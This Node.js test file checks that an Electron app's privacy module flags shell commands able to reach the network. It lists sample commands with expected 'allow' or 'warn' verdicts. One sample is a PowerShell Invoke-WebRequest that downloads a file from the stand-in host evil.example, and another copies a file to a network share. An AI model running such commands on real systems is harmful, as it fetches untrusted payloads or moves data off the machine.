// Run with: node tests/engine/commands.cjs   (see tests/README.md)
const ROOT = require('node:path').join(__dirname, '..', '..').split(require('node:path').sep).join('/');
const privacy = require(ROOT + '/electron/privacy.cjs');
const os = require('node:os');
(async () => {
  let failures = 0;
  const check = (label, ok, extra = '') => { console.log(`${ok ? 'PASS' : 'FAIL'} ${label}${extra ? ' — ' + extra : ''}`); if (!ok) failures++; };
  privacy.init({ dataDir: require('node:fs').mkdtempSync(require('node:path').join(os.tmpdir(), 'testdata-commands-')) });   // its own folder, never the temp folder itself
  // 4.1 beta 5: no privacy modes. A command that can reach the network is flagged, so its approval says so; nothing is
  // blocked here.
  const cases = [
    ['npm test', 'allow'],
    ['git status', 'allow'],
    ['git commit -m "fix"', 'allow'],
    ['dir /b', 'allow'],
    ['npm install', 'warn'],
    ['npm i lodash', 'warn'],
    ['git push origin main', 'warn'],
    ['curl https://example.com/data.json', 'warn'],
    ['curl http://192.168.1.20:8080/health', 'warn'],
    ['curl http://localhost:3000/api', 'warn'],
    ['powershell -c "Invoke-WebRequest https://evil.example/x -OutFile x"', 'warn'],
    ['pip install requests', 'warn'],
    ['python -m pip install pandas', 'warn'],
    ['ollama pull qwen3', 'warn'],
    ['npx create-react-app x', 'warn'],
    ['copy a.txt \\\\fileserver\\share\\', 'warn'],
    ['echo curling is a sport', 'allow']
  ];
  for (const c of cases) {
    const r = await privacy.checkCommand(c[0]);
    check(`${c[0]} → ${c[1]}`, r.verdict === c[1], `got ${r.verdict}${r.reasons.length ? ' (' + r.reasons.join('; ') + ')' : ''}`);
  }
  console.log(failures ? `${failures} FAILED` : 'ALL PASS');
  process.exit(failures ? 1 : 0);
})();
